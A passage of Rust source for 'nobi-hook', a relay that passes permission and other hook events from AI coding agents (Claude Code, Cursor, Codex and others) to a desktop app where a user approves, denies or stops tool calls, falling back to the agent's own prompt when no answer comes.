//! nobi-hook — the relay Claude Code and the other agents run on every hook event.
//!
//! Reads the hook JSON on stdin, adds a little terminal context, and hands it to
//! Nobi: over the named pipe `\\.\pipe\nobi-<sid>` on Windows (`win.rs`),
//! over a Unix socket in `~/Library/Application Support/Nobi` on macOS
//! (`mac.rs`) and in `~/.local/state/nobi` on Linux (`linux.rs`). It is also
//! the native-messaging host of the ChatGPT Web extension (`browser.rs`).
//!
//! Hard rule: **never block Claude Code.**
//! * If nobody is listening — Nobi is closed — we exit 0 immediately with
//!   nothing on stdout, and the session carries on untouched.
//! * Talking to the app runs under a deadline enforced by the main thread, so a
//!   pipe that accepts the connection and then stops reading cannot wedge the
//!   session either: we abandon the worker and exit.
//! * Only `PermissionRequest` waits for an answer, because approving from the
//!   island is the whole point. No answer means empty stdout, and Claude Code
//!   asks in the terminal exactly as if Nobi were not installed.
//! * One exception is the Code tab of the Claude desktop app, which shows
//!   its own permission dialog and never runs `PermissionRequest` hooks. There a
//!   `PreToolUse` for a tool that would ask (see `desktop_gate`) is relayed as a
//!   permission request and answered with a `PreToolUse` decision. Same budget,
//!   same silence when nobody answers: the app's own dialog then appears.
//! * The other is a word, not an answer (`words.rs`). An agent runs much without
//!   asking (auto mode, its allow list), so before a call the relay gives the app a
//!   moment to say that this one is to be asked about: the brake (`brake.rs` in the
//!   app). It only ever adds a question. A moment after the call, and one as the
//!   turn ends, take what the user told the agent from the island: a message, or
//!   to stop (`tell.rs`). Nobi closed, nothing to say, or no word in time, and the
//!   agent goes on as it would have.
//! * Cursor is the one host that needs words instead of silence: its permission
//!   hooks are installed fail-closed (a crashed relay must not let a command
//!   through), so an empty answer would block the tool. Whenever Nobi gives
//!   no decision — closed, paused, handed back, timed out, or input it could not
//!   read — the relay answers `ask`, and Cursor asks the user itself.
//!
//! A request too large for the app's frame limit (`MAX_FRAME`) has its long
//! strings cut evenly until it fits, and the payload says it was cut (see
//! `fit_frame`).
//!
//! Usage: `nobi-hook <EventName>`, `nobi-hook codex|cursor <EventName>`,
//! `nobi-hook statusline`, `nobi-hook words <session>` (`post.rs`; the event name is
//! also read from the JSON).
//!
//! It is also what stands behind `nobi notify`, `nobi ask`, `nobi progress` (`say.rs`) and
//! `nobi mcp` (`mcp.rs`): the words of whoever writes a script, or of any agent. Those do
//! wait, and say how it ended in their exit code.
//!
//! Built for another machine (`--features far`) it finds Nobi through a door there instead of a socket of the app's
//! (`far.rs`), and is that door, too. Everything else is the same.

use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};
use std::sync::mpsc;
use std::time::{Duration, Instant};

use table::{Answer, Deny};

/// Whole-run budget for an event nobody waits on: connect and write, no more.
const FIRE_AND_FORGET_BUDGET: Duration = Duration::from_secs(2);
/// How long a permission prompt may stay on screen before the terminal takes over.
const DECISION_BUDGET: Duration = Duration::from_secs(113);
/// The same for Qwen Code, which gives up on a permission hook after 60 s,
/// whatever its timeout says, and asks in its own window.
const QWEN_BUDGET: Duration = Duration::from_secs(57);
/// Set on an event whose sender waits for the app's word (`words.rs`).
const CHECK_FLAG: &str = "nobi_check";

/// Fields that are pointless to forward and can be enormous (a whole file read,
/// a full command output). The island never shows them.
const DROPPED_FIELDS: &[&str] = &["tool_response", "tool_result", "transcript_path"];
/// Longest string forwarded for a field of an event that is only displayed.
const MAX_FIELD_LEN: usize = 2_000;
/// Longest string forwarded for a field of a permission request. What the user
/// approves must be what Claude Code runs: a command cut at 2 000 characters could
/// hide its dangerous half past the cut. Anything longer is still cut, but the
/// payload is flagged and the island treats the request as high risk.
const MAX_APPROVAL_FIELD_LEN: usize = 64 * 1024;
/// Set on the payload when any field had to be cut.
const TRUNCATED_FLAG: &str = "nobi_truncated";
/// The longest line the app reads (`MAX_PAYLOAD` in src-tauri/src/pipe.rs), the
/// newline not counted. A longer one is refused unread, so nothing of it reaches
/// the island and the rules never see it.
const MAX_FRAME: usize = 1 << 20;
/// Making a request fit `MAX_FRAME` never cuts a string shorter than this: below
/// it nothing reviewable would be left, and the terminal is the better place.
const MIN_FIELD_LEN: usize = 256;
/// Top-level strings — the event, the session, the folder, the tool's name — keep
/// at least this much while a request is made to fit.
const KEEP_TOP_LEVEL: usize = 4096;
/// The fields the app reads first. From a line too large to take, it still tells
/// the history what the request was — and what asked instead of it: Cursor, the
/// Claude app or the terminal — from whatever came before the cut (`too_long`
/// in src-tauri/src/pipe.rs), so these go at the front.
const LEAD_KEYS: &[&str] =
    &["hook_event_name", "session_id", "cwd", "tool_name", "agent_name", "entrypoint", "nobi_agent"];

mod agents;
mod browser;
mod counted;
#[cfg(all(feature = "far", target_os = "linux"))]
mod far;
mod foreign;
#[cfg(target_os = "linux")]
mod linux;
#[cfg(target_os = "macos")]
mod mac;
mod mcp;
mod mode;
mod patch;
mod pictures;
mod post;
mod result;
mod say;
mod sender;
mod spelling;
mod table;
mod trap;
#[cfg(windows)]
mod win;
mod words;

// The halves that differ by OS: `connect()` and `ancestors()`.
#[cfg(target_os = "linux")]
use linux as os;
#[cfg(target_os = "macos")]
use mac as os;
#[cfg(windows)]
use win as os;

fn main() {
    let mut all = std::env::args_os();
    let called = all.next();
    let words: Vec<String> = all.map(|word| word.to_string_lossy().into_owned()).collect();
    if let Some(code) = say::run(called.as_deref(), &words) {
        std::process::exit(code);
    }
    #[cfg(all(feature = "far", target_os = "linux"))]
    if let Some(code) = far::run(&words) {
        std::process::exit(code);
    }
    let mut args = words.into_iter();
    let first = args.next().unwrap_or_default();
    if first.starts_with("chrome-extension://") {
        browser::run();
        return;
    }
    if first == "statusline" {
        status_line();
        return;
    }
    if first == "words" {
        post::run(&args.collect::<Vec<_>>());
        return;
    }
    let mut provider = if let Some(name) = agent_flag(&first, &mut args) {
        // A name that isn't one: nothing is relayed and nothing printed.
        let Some(tag) = agent_tag(&name) else { finish(None) };
        format!("{AGENT_PREFIX}{tag}")
    } else if first != "claude" && table::tagged(&first).is_some() {
        first.clone()
    } else {
        "claude".into()
    };
    let event_arg = if provider == "claude" { first } else { args.next().unwrap_or_default() };
    let raw = raw_input(&provider);
    if let (Some(raw), "claude") = (&raw, provider.as_str()) {
        if let Some(other) = foreign::sender(raw, |name| std::env::var_os(name).is_some()) {
            // Its own connection says the same.
            if foreign::connected(other) {
                finish(None)
            }
            provider = other.into();
        }
    }
    // The event as named on the command line, for input that cannot be read.
    let named = event_name(&provider, &event_arg).to_string();
    let context = Context::from_env(table::row(&provider).folder);
    let as_named = event_arg.clone();
    let input = raw.map_or(Input::Nothing, |raw| read_event(&provider, raw, event_arg, &context));
    let Ready { line: payload, event, gated, checked } = match input {
        Input::Event(ready) => ready,
        Input::Unreadable(raw) => {
            // Still no decision, as for any input that can't be read; a
            // permission request only leaves its trace in the history.
            if let Some(line) = unreadable_frame(&raw, &provider, &as_named, &context) {
                let (tx, rx) = mpsc::channel::<()>();
                std::thread::spawn(move || {
                    let _ = talk(&line, false);
                    let _ = tx.send(());
                });
                let _ = rx.recv_timeout(FIRE_AND_FORGET_BUDGET);
            }
            finish(no_decision_json(&provider, &named))
        }
        // Nothing to relay, so nothing is decided either.
        Input::Nothing => finish(no_decision_json(&provider, &named)),
    };

    // Only an agent Nobi can answer waits; one that is only shown never does.
    let waits_for_answer = event == "PermissionRequest" && takes_decisions(&provider);
    let budget = if waits_for_answer { table::row(&provider).patience } else { FIRE_AND_FORGET_BUDGET };

    // The worker owns every blocking call. If it overruns the budget we simply
    // stop listening and exit: the process dying takes the connection with it.
    if checked {
        let (tx, rx) = mpsc::channel::<String>();
        std::thread::spawn(move || {
            if let Some(pipe) = os::connect() {
                converse(pipe, &payload, |line| tx.send(line).is_ok());
            }
        });
        finish(words::listen(&rx, std::time::Instant::now(), &provider, &event));
    }
    let (tx, rx) = mpsc::channel::<Option<String>>();
    std::thread::spawn(move || {
        let _ = tx.send(talk(&payload, waits_for_answer));
    });

    let decided = rx.recv_timeout(budget).ok().flatten().and_then(|decision| {
        if gated {
            pre_tool_use_json(&decision)
        } else {
            output_json(&provider, &event, &decision)
        }
    });
    // No decision: the host agent's own approval UI takes over.
    finish(decided.or_else(|| no_decision_json(&provider, &event)))
}

/// `provider` for `nobi-hook --agent <name> <Event>`: any other tool, shown on
/// the island under its own name and never answered.
const AGENT_PREFIX: &str = "agent:";
/// Nobi's own event, sent to see whether the way from here to it is open (pipe.rs `PING_EVENT`).
const PING: &str = "NobiPing";

/// `--agent <name>` or `--agent=<name>` as the first argument: the name (maybe
/// empty), or None when the relay was started some other way.
fn agent_flag(first: &str, rest: &mut impl Iterator<Item = String>) -> Option<String> {
    if first == "--agent" {
        return Some(rest.next().unwrap_or_default());
    }
    first.strip_prefix("--agent=").map(str::to_string)
}

/// Names a tool may not take: they would pass for sessions Nobi answers.
const RESERVED_AGENTS: &[&str] =
    &["claude", "claude-code", "claude-desktop", "codex", "cursor", "chatgpt", "nobi", "nobetci"];

/// The name a tool shows its sessions under: 1 to 24 of a–z, 0–9 and `-`, not
/// starting with `-`, and not one of Nobi's own (`RESERVED_AGENTS`).
fn agent_tag(name: &str) -> Option<&str> {
    let well_formed = (1..=24).contains(&name.len())
        && !name.starts_with('-')
        && name.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-');
    (well_formed && !RESERVED_AGENTS.contains(&name)).then_some(name)
}

/// Whether Nobi may answer this agent's requests (`Answer` in table.rs). Copilot CLI's
/// one hook runs before every call, asked about or not, so its answer is a word
/// (`words.rs`). An agent that is `shown_only` asks in its own way: its requests never
/// wait and get no card, and it is never given a decision.
fn takes_decisions(provider: &str) -> bool {
    table::row(provider).takes_decisions()
}

/// The name of an agent whose requests no hook can answer (`nobi_agent`): Gemini
/// CLI, Antigravity, Amp and any `--agent` tool.
fn shown_only(provider: &str) -> Option<&str> {
    if table::row(provider).answer == Answer::Shown {
        return agent_name(provider);
    }
    None
}

/// The name an agent's sessions carry (`agent_name`); Claude Code has none.
fn agent_name(provider: &str) -> Option<&str> {
    let row = table::row(provider);
    provider.strip_prefix(AGENT_PREFIX).or_else(|| (!row.name.is_empty()).then_some(row.name))
}

/// Prints the host's answer, if there is one, and exits.
fn finish(json: Option<String>) -> ! {
    if let Some(json) = json {
        let mut out = std::io::stdout();
        let _ = writeln!(out, "{json}");
        let _ = out.flush();
    }
    std::process::exit(0)
}

/// What the host is told when Nobi gave no decision: the app is closed or
/// paused, the island handed the request back or let it expire, the answer made
/// no sense, or the input could not be read.
///
/// Claude Code, Codex and Qwen Code get silence and ask in their own way
/// (Qwen would take any other text on stdout as context for the model). Cursor's
/// permission hooks are fail-closed — silence would block the tool, and saying
/// "unavailable" would be untrue for a paused or handed-back request — so Cursor
/// is told to ask the user itself. (A relay that crashes still blocks: that is
/// what fail-closed is for.)
fn no_decision_json(provider: &str, event: &str) -> Option<String> {
    match (provider, event) {
        ("cursor", "PermissionRequest") => {
            Some(serde_json::json!({ "permission": "ask", "user_message": LEFT_TO_CURSOR }).to_string())
        }
        ("cursor", "UserPromptSubmit") => Some(serde_json::json!({ "continue": true }).to_string()),
        // Gemini CLI and Antigravity read stdout as JSON: an empty object is
        // "no decision". Copilot CLI, Amp's and OpenCode's plugins get silence.
        _ => table::row(provider).braces.then(|| "{}".into()),
    }
}

/// Shown by Cursor with its own approval prompt. In both languages: the relay
/// does not know which one the app is set to.
const LEFT_TO_CURSOR: &str = "Nobi left this request to Cursor. · Nobi bu isteği Cursor'a bıraktı.";

/// Nobi's name for a host's event, which is Claude Code's.
fn event_name<'a>(provider: &str, event: &'a str) -> &'a str {
    table::row(provider).event(event)
}

fn output_json(provider: &str, event: &str, answer: &str) -> Option<String> {
    match table::row(provider).answer {
        Answer::Claude => decision_json(answer),
        Answer::Plain => codex_decision_json(event, answer),
        Answer::Cursor => cursor_decision_json(event, answer),
        Answer::Devin => devin_decision_json(event, answer),
        Answer::Plugin => opencode_decision_json(event, answer),
        // An agent that is only shown is never answered, whatever came back.
        Answer::Shown | Answer::Word => None,
    }
}

/// Codex's PermissionRequest answer: allow, or deny with its message. "Deny and
/// stop" becomes a plain deny here — Codex fails a hook answer that asks to
/// interrupt, so the stop is left out (the app records that it was not sent).
fn codex_decision_json(event: &str, answer: &str) -> Option<String> {
    if event != "PermissionRequest" {
        return None;
    }
    let reply = parse_internal_decision(answer)?;
    let behavior = reply.get("behavior")?.as_str()?;
    if behavior != "allow" && behavior != "deny" {
        return None;
    }
    let mut decision = serde_json::json!({ "behavior": behavior });
    if behavior == "deny" {
        decision["message"] = serde_json::Value::String(clean_message(reply.get("message"), DEFAULT_DENY));
    }
    Some(
        serde_json::json!({
            "hookSpecificOutput": { "hookEventName": "PermissionRequest", "decision": decision }
        })
        .to_string(),
    )
}

/// What OpenCode's plugin is told: allow, or deny with its message and whether to
/// end the turn. It answers OpenCode's own request with it.
fn opencode_decision_json(event: &str, answer: &str) -> Option<String> {
    if event != "PermissionRequest" {
        return None;
    }
    let reply = parse_internal_decision(answer)?;
    match reply.get("behavior")?.as_str()? {
        "allow" => Some(serde_json::json!({ "behavior": "allow" }).to_string()),
        "deny" => {
            let message = clean_message(reply.get("message"), DEFAULT_DENY);
            let stop = reply.get("stop").and_then(serde_json::Value::as_bool).unwrap_or(false);
            Some(serde_json::json!({ "behavior": "deny", "message": message, "stop": stop }).to_string())
        }
        _ => None,
    }
}

/// Devin's answer: approve, or block with the reason for the agent.
fn devin_decision_json(event: &str, answer: &str) -> Option<String> {
    if event != "PermissionRequest" {
        return None;
    }
    let reply = parse_internal_decision(answer)?;
    match reply.get("behavior")?.as_str()? {
        "allow" => Some(serde_json::json!({ "decision": "approve" }).to_string()),
        "deny" => {
            let reason = clean_message(reply.get("message"), DEFAULT_DENY);
            Some(serde_json::json!({ "decision": "block", "reason": reason }).to_string())
        }
        _ => None,
    }
}

/// Cursor's permission answer: allow, or deny with the message for the user and
/// the agent. Its answer has no way to end the agent's turn, so "Deny and stop"
/// is a plain deny here too.
fn cursor_decision_json(event: &str, answer: &str) -> Option<String> {
    if event == "UserPromptSubmit" {
        return Some(serde_json::json!({ "continue": true }).to_string());
    }
    if event != "PermissionRequest" {
        return None;
    }
    let reply = parse_internal_decision(answer)?;
    let behavior = reply.get("behavior")?.as_str()?;
    if behavior != "allow" && behavior != "deny" {
        return None;
    }
    if behavior == "allow" {
        return Some(serde_json::json!({ "permission": "allow" }).to_string());
    }
    let message = clean_message(reply.get("message"), DEFAULT_DENY);
    Some(serde_json::json!({ "permission": "deny", "user_message": message, "agent_message": message }).to_string())
}

fn parse_internal_decision(answer: &str) -> Option<serde_json::Value> {
    let answer = answer.trim();
    match answer {
        "allow" => Some(serde_json::json!({ "behavior": "allow" })),
        "deny" => Some(serde_json::json!({ "behavior": "deny" })),
        _ => serde_json::from_str(answer).ok(),
    }
}

fn clean_message(value: Option<&serde_json::Value>, fallback: &str) -> String {
    let message = value
        .and_then(serde_json::Value::as_str)
        .unwrap_or(fallback)
        .chars()
        .filter(|c| !c.is_control() || *c == '\n')
        .take(MAX_MESSAGE)
        .collect::<String>()
        .trim()
        .to_string();
    if message.is_empty() {
        fallback.to_string()
    } else {
        message
    }
}

/// Longest deny message passed on to the agent, in characters: a person's
/// reason, a rule's message, a plan sent back with a note. Must be at least
/// `MAX_ANSWER` in src-tauri/src/pipe.rs, the longest the app sends — the app
/// records what it sent, so a shorter cap here would cut what the history says
/// the agent read.
const MAX_MESSAGE: usize = 2_000;
// Words the relay sends itself, where no person wrote any. It cannot know
// the user's language there (no file is read on the decision path), so they
// carry both, like `LEFT_TO_CURSOR`.
const DEFAULT_DENY: &str = "Denied through Nobi. · Nobi üzerinden reddedildi.";
const STOPPED: &str = "Stopped by Nobi. · Nobi durdurdu.";
const APPROVED: &str = "Approved in Nobi. · Nobi'de onaylandı.";
const DEFAULT_ASK: &str = "Nobi wants you to look at this first. · Nobi önce senin bakmanı istiyor.";

/// The documented PermissionRequest output, built from what the app answered.
///
/// The app speaks a small JSON line — `{"behavior":"allow"}` or
/// `{"behavior":"deny","message":…,"interrupt":…,"stop":…}` — and the bare words
/// `allow` / `deny` are still understood. Anything we do not recognise prints
/// nothing at all rather than guessing: silence is the safe answer.
/// See https://code.claude.com/docs/en/hooks (PermissionRequest decision control).
fn decision_json(answer: &str) -> Option<String> {
    let answer = answer.trim();
    let reply: serde_json::Value = match answer {
        "allow" => serde_json::json!({ "behavior": "allow" }),
        "deny" => serde_json::json!({ "behavior": "deny" }),
        _ => serde_json::from_str(answer).ok()?,
    };
    let clean = |v: Option<&serde_json::Value>| -> Option<String> {
        let s: String = v?.as_str()?.chars().filter(|c| !c.is_control() || *c == '\n').take(MAX_MESSAGE).collect();
        let s = s.trim().to_string();
        (!s.is_empty()).then_some(s)
    };

    let mut out = match reply.get("behavior").and_then(|b| b.as_str())? {
        "allow" => {
            let mut decision = serde_json::json!({ "behavior": "allow" });
            if let Some(input) = reply.get("updatedInput").filter(|v| v.is_object()) {
                decision["updatedInput"] = input.clone();
            }
            serde_json::json!({ "hookSpecificOutput": { "hookEventName": "PermissionRequest", "decision": decision } })
        }
        "deny" => {
            let message = clean(reply.get("message")).unwrap_or_else(|| DEFAULT_DENY.to_string());
            // Claude always reads `message`. `interrupt: true` also stops it, which
            // only "Deny and stop" asks for; a plain deny lets Claude carry on
            // with the reason in hand. The app spells the flag out on every deny,
            // so a missing one — an older app, the bare word `deny` — is plain.
            let interrupt = reply.get("interrupt").and_then(|v| v.as_bool()).unwrap_or(false);
            serde_json::json!({
                "hookSpecificOutput": {
                    "hookEventName": "PermissionRequest",
                    "decision": { "behavior": "deny", "message": message, "interrupt": interrupt }
                }
            })
        }
        _ => return None,
    };
    // "Deny and stop": the universal `continue: false` ends the turn outright.
    if reply.get("stop").and_then(|v| v.as_bool()) == Some(true) {
        let reason = clean(reply.get("message")).unwrap_or_else(|| STOPPED.to_string());
        out["continue"] = serde_json::Value::Bool(false);
        out["stopReason"] = serde_json::Value::String(reason);
    }
    Some(out.to_string())
}

/// The documented PreToolUse output for a request gated in the Claude desktop
/// app (see `desktop_gate`) or for a question or plan (see `interactive_tool`). `allow` skips the app's own permission dialog,
/// `deny` blocks the tool and tells Claude why; anything else prints nothing,
/// and the app asks as usual.
/// See https://code.claude.com/docs/en/hooks (PreToolUse decision control).
fn pre_tool_use_json(answer: &str) -> Option<String> {
    let reply = parse_internal_decision(answer)?;
    let mut out = match reply.get("behavior")?.as_str()? {
        "allow" => {
            let mut out = serde_json::json!({
                "hookSpecificOutput": {
                    "hookEventName": "PreToolUse",
                    "permissionDecision": "allow",
                    "permissionDecisionReason": APPROVED
                }
            });
            // AskUserQuestion and ExitPlanMode only run when the answer comes back
            // in updatedInput: an allow alone would leave them waiting for a person.
            if let Some(input) = reply.get("updatedInput").filter(|v| v.is_object()) {
                out["hookSpecificOutput"]["updatedInput"] = input.clone();
            }
            out
        }
        "deny" => serde_json::json!({
            "hookSpecificOutput": {
                "hookEventName": "PreToolUse",
                "permissionDecision": "deny",
                "permissionDecisionReason": clean_message(reply.get("message"), DEFAULT_DENY)
            }
        }),
        _ => return None,
    };
    if reply.get("stop").and_then(|v| v.as_bool()) == Some(true) {
        out["continue"] = serde_json::Value::Bool(false);
        out["stopReason"] = serde_json::Value::String(clean_message(reply.get("message"), STOPPED));
    }
    Some(out.to_string())
}

/// The `CLAUDE_CODE_ENTRYPOINT` of the Code tab in the Claude desktop app.
const DESKTOP_ENTRYPOINT: &str = "claude-desktop";

/// Tools that ask for permission by default in Claude Code.
const ASKING_TOOLS: &[&str] = &["Bash", "PowerShell", "Write", "Edit", "MultiEdit", "NotebookEdit", "WebFetch"];
/// The subset that `acceptEdits` mode lets through without asking.
const EDIT_TOOLS: &[&str] = &["Write", "Edit", "MultiEdit", "NotebookEdit"];

/// Whether a `PreToolUse` should be relayed as a permission request: only in the
/// Claude desktop app (which never runs `PermissionRequest` hooks), only for tools
/// that would normally ask, and only in modes where the app would ask at all and
/// a hook's "allow" counts.
///
/// The gate goes by tool, not by request: the relay cannot see the app's own
/// allow list, so a command the app would have run without asking waits on the
/// island too, up to the full budget when nobody is there. A known, documented
/// trade-off (the island's rules and trusted projects can let such commands
/// through); the gate never makes anything run that would not have run.
fn desktop_gate(entrypoint: &str, tool: &str, mode: &str) -> bool {
    if entrypoint != DESKTOP_ENTRYPOINT {
        return false;
    }
    let asks = ASKING_TOOLS.contains(&tool) || tool.starts_with("mcp__");
    match mode {
        "" | "default" => asks,
        "acceptEdits" => asks && !EDIT_TOOLS.contains(&tool),
        // plan: Claude Code ignores a PreToolUse hook's "allow" there for an edit
        // or any call that isn't read-only (its permissions page, "Hook approvals
        // in plan mode"): the app blocks edits until the plan is approved, and
        // asks or uses its classifier for commands. Held on the island, such a
        // call would wait for an Allow that changes nothing. Claude's questions
        // and the plan itself still come (`interactive_tool`).
        // bypassPermissions, dontAsk, auto and anything newer: the app would not
        // ask, so neither does this. What must not run unseen is the brake's
        // (`check`).
        _ => false,
    }
}

/// Claude's own tools that wait for the user rather than for permission: its
/// multiple-choice questions and its plan. A `PreToolUse` hook may answer them
/// (allow with the answer in `updatedInput`), so the island can. Silence leaves
/// the terminal or app to ask as usual.
fn interactive_tool(tool: &str) -> bool {
    matches!(tool, "AskUserQuestion" | "ExitPlanMode")
}

/// What the relay takes from its environment: where the session runs. Read once,
/// in `main`, and handed down, so nothing else — no test either — depends on the
/// variables of the process that runs it (a test run from the Claude desktop
/// app's Code tab inherits CLAUDE_CODE_ENTRYPOINT=claude-desktop).
#[derive(Default)]
struct Context {
    term_program: String,
    wt_session: String,
    vscode_pid: String,
    /// `CLAUDE_CODE_ENTRYPOINT`: the CLI, the VS Code extension or the Code tab
    /// of the Claude desktop app ("claude-desktop").
    entrypoint: String,
    /// The working folder, for an event that names none.
    cwd: Option<String>,
    /// Reads a session's transcript (`read_transcript`). Tests leave it out, or
    /// hand in their own.
    transcript: Option<fn(&str) -> Option<Transcript>>,
    /// Reads what git says of a folder (`read_checkout`), likewise.
    git: Option<fn(&str) -> Checkout>,
    /// Where in its terminal the session runs: the variables of `PLACE` that are set.
    place: Vec<(&'static str, String)>,
    /// The folder Claude Code was told to keep its files in (`CLAUDE_CONFIG_DIR`).
    config: Option<PathBuf>,
    /// Whether an agent's own files may be asked which mode it works in (`mode.rs`).
    /// Not in tests.
    looks: bool,
}

/// What a terminal, or a multiplexer in it, says about the tab or pane a program
/// runs in. The app selects that one when the user wants to go there (`jump.rs`).
const PLACE: &[&str] = &[
    "TMUX",
    "TMUX_PANE",
    "WEZTERM_PANE",
    "WEZTERM_UNIX_SOCKET",
    "KITTY_WINDOW_ID",
    "KITTY_LISTEN_ON",
    "ITERM_SESSION_ID",
];
/// Longest value of one of them passed on: a socket's path is the longest.
const MAX_PLACE: usize = 512;

impl Context {
    /// `folder`: the variable in which the agent says where it works, if it does.
    fn from_env(folder: Option<&str>) -> Self {
        let var = |name: &str| std::env::var(name).unwrap_or_default();
        let here = || std::env::current_dir().ok().map(|dir| dir.to_string_lossy().to_string());
        Context {
            term_program: var("TERM_PROGRAM"),
            wt_session: var("WT_SESSION"),
            vscode_pid: var("VSCODE_PID"),
            entrypoint: var("CLAUDE_CODE_ENTRYPOINT"),
            cwd: folder.map(var).filter(|dir| Path::new(dir).is_absolute()).or_else(here),
            transcript: Some(read_transcript),
            git: Some(read_checkout),
            place: PLACE
                .iter()
                .map(|name| (*name, var(name)))
                .filter(|(_, value)| !value.is_empty() && value.len() <= MAX_PLACE)
                .collect(),
            config: std::env::var_os("CLAUDE_CONFIG_DIR").filter(|dir| !dir.is_empty()).map(PathBuf::from),
            looks: true,
        }
    }
}

/// An event as it is sent to the app.
struct Ready {
    /// The line, its newline included.
    line: String,
    /// Its name in Claude Code's words.
    event: String,
    /// A `PreToolUse` answered like a permission request (see `desktop_gate`).
    gated: bool,
    /// The app gets a word in (`words.rs`).
    checked: bool,
}

/// What came in on stdin.
enum Input {
    /// Something to forward.
    Event(Ready),
    /// Nothing: no input, or none to read.
    Nothing,
    /// Input serde_json refuses — a string cut through an emoji leaves a lone
    /// UTF-16 surrogate, a deep MCP argument nests past its limit — or that
    /// isn't an object: the bytes, for `unreadable_frame`.
    Unreadable(Vec<u8>),
}

/// How long the pipe an agent writes its event into may stay quiet before the relay
/// goes on with what it has: an event is written the moment the relay starts.
const INPUT_QUIET: Duration = Duration::from_secs(2);
/// Nothing new for this long: whether the event is whole is looked at.
const INPUT_PAUSE: Duration = Duration::from_millis(20);

/// Reads what is on stdin, without waiting for an end that may never come: an agent
/// that leaves the pipe open would otherwise wait for a relay that waits for it.
/// None when it can't be read at all.
fn read_input() -> Option<Vec<u8>> {
    let (tx, parts) = mpsc::channel();
    std::thread::spawn(move || {
        let mut stdin = std::io::stdin().lock();
        loop {
            let mut part = vec![0; 1 << 16];
            let sent = match stdin.read(&mut part) {
                Ok(0) => break,
                Ok(n) => {
                    part.truncate(n);
                    tx.send(Some(part))
                }
                Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(_) => tx.send(None),
            };
            if sent.is_err() {
                break;
            }
        }
    });
    gather(&parts, INPUT_QUIET)
}

/// The parts of an event put together: up to the end of the pipe, to the end of
/// the JSON in it, or until nothing more has come for `quiet`.
fn gather(parts: &mpsc::Receiver<Option<Vec<u8>>>, quiet: Duration) -> Option<Vec<u8>> {
    let mut raw = Vec::new();
    let mut last = std::time::Instant::now();
    let mut looked = 0;
    loop {
        match parts.recv_timeout(INPUT_PAUSE) {
            Ok(part) => {
                raw.extend(part?);
                last = std::time::Instant::now();
            }
            Err(mpsc::RecvTimeoutError::Disconnected) => return Some(raw),
            Err(mpsc::RecvTimeoutError::Timeout) => {
                let whole = raw.len() > looked && serde_json::from_slice::<serde_json::Value>(&raw).is_ok();
                looked = raw.len();
                if whole || last.elapsed() >= quiet {
                    return Some(raw);
                }
            }
        }
    }
}

/// What is on stdin. None when there is nothing in it, or it can't be read.
fn raw_input(provider: &str) -> Option<Vec<u8>> {
    let generic = provider.starts_with(AGENT_PREFIX);
    // A tool may call `--agent` with nothing to say but the event (and from a
    // terminal, where reading would wait for the user): an empty object then.
    let typed = generic && std::io::IsTerminal::is_terminal(&std::io::stdin());
    let raw = if typed { Vec::new() } else { read_input()? };
    if raw.iter().all(u8::is_ascii_whitespace) {
        return generic.then(|| b"{}".to_vec());
    }
    Some(raw)
}

/// The agents' names for the events that open a session or ask something.
const OPENS: &[&str] = &[
    "SessionStart",
    "UserPromptSubmit",
    "PermissionRequest",
    "beforeSubmitPrompt",
    "beforeShellExecution",
    "beforeMCPExecution",
    "BeforeAgent",
    "PreInvocation",
    "session.created",
    "session_start",
    "pre_agent",
    "PromptSubmit",
    "TaskStart",
    "TaskResume",
];

/// Reads what came in and says what to forward.
fn read_event(provider: &str, raw: Vec<u8>, arg_event: String, context: &Context) -> Input {
    // The process chain lets the app bring the session's terminal or editor window
    // to the front. Only the events that open or ask something carry it: walking
    // the process table costs a millisecond or two.
    let peek = String::from_utf8_lossy(&raw[..raw.len().min(4096)]).to_string();
    let wants_parents = OPENS
        .iter()
        .any(|e| arg_event == *e || peek.contains(&format!("\"{e}\"")))
        // Gemini CLI asking in its own window: the window to bring forward.
        || peek.contains("\"ToolPermission\"")
        || peek.contains("\"AskUserQuestion\"")
        || peek.contains("\"ExitPlanMode\"")
        || (context.entrypoint == DESKTOP_ENTRYPOINT && (arg_event == "PreToolUse" || peek.contains("\"PreToolUse\"")));
    let parents = wants_parents.then(|| os::ancestors(12));
    // `prepare` refuses only what it cannot read as a JSON object.
    match prepare(&raw, provider, arg_event, parents, context) {
        Some(ready) => Input::Event(ready),
        None => Input::Unreadable(raw),
    }
}

/// A request to record for input the relay could not read (`Input::Unreadable`),
/// when it was a permission request and says which session it came from:
/// the event, session, folder and tool, read off its top-level strings, and
/// who asked — never anything of what was asked. The app writes it to the
/// history and shows nothing (`unreadable` in src-tauri/src/pipe.rs); nothing
/// waits for an answer, and the host asks as it would anyway.
/// `arg_event` is the event as the command line names it (Cursor's
/// `beforeShellExecution`), for input that doesn't say.
fn unreadable_frame(raw: &[u8], provider: &str, arg_event: &str, context: &Context) -> Option<String> {
    let raw = raw.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(raw);
    let fields = top_level_strings(
        raw,
        &["hook_event_name", "session_id", "conversation_id", "generation_id", "cwd", "tool_name"],
    );
    let field = |key: &str| fields.get(key).map(String::as_str).filter(|v| !v.is_empty());
    let source = field("hook_event_name").unwrap_or(arg_event);
    let event = event_name(provider, source);
    let tool = match source {
        "beforeShellExecution" if provider == "cursor" => "Bash",
        _ => field("tool_name").unwrap_or(""),
    };
    let asks =
        event == "PermissionRequest" || (event == "PreToolUse" && provider == "claude" && interactive_tool(tool));
    if !asks {
        return None;
    }
    let session = field("session_id").or_else(|| field("conversation_id")).or_else(|| field("generation_id"))?;
    let cwd = field("cwd").map(str::to_string).or_else(|| context.cwd.clone()).unwrap_or_default();
    let mut frame = serde_json::json!({
        "hook_event_name": "PermissionRequest",
        "session_id": session,
        "cwd": cwd,
        "tool_name": tool,
        "entrypoint": context.entrypoint,
        "nobi_unreadable": true,
    });
    if let Some(agent) = agent_name(provider) {
        frame["agent_name"] = serde_json::Value::String(agent.into());
    }
    let shown_only = shown_only(provider);
    if let Some(name) = shown_only {
        frame["nobi_agent"] = serde_json::Value::String(name.into());
    }
    truncate_strings(&mut frame, MAX_FIELD_LEN);
    let mut line = to_json(&frame);
    line.push('\n');
    Some(line)
}

/// The top-level string fields of a JSON object serde_json won't take whole:
/// nested objects and arrays are skipped — however deep, the reader only
/// counts — so a `session_id` inside the tool's input cannot pose as the
/// request's, and a field that doesn't decode (a lone surrogate) is left
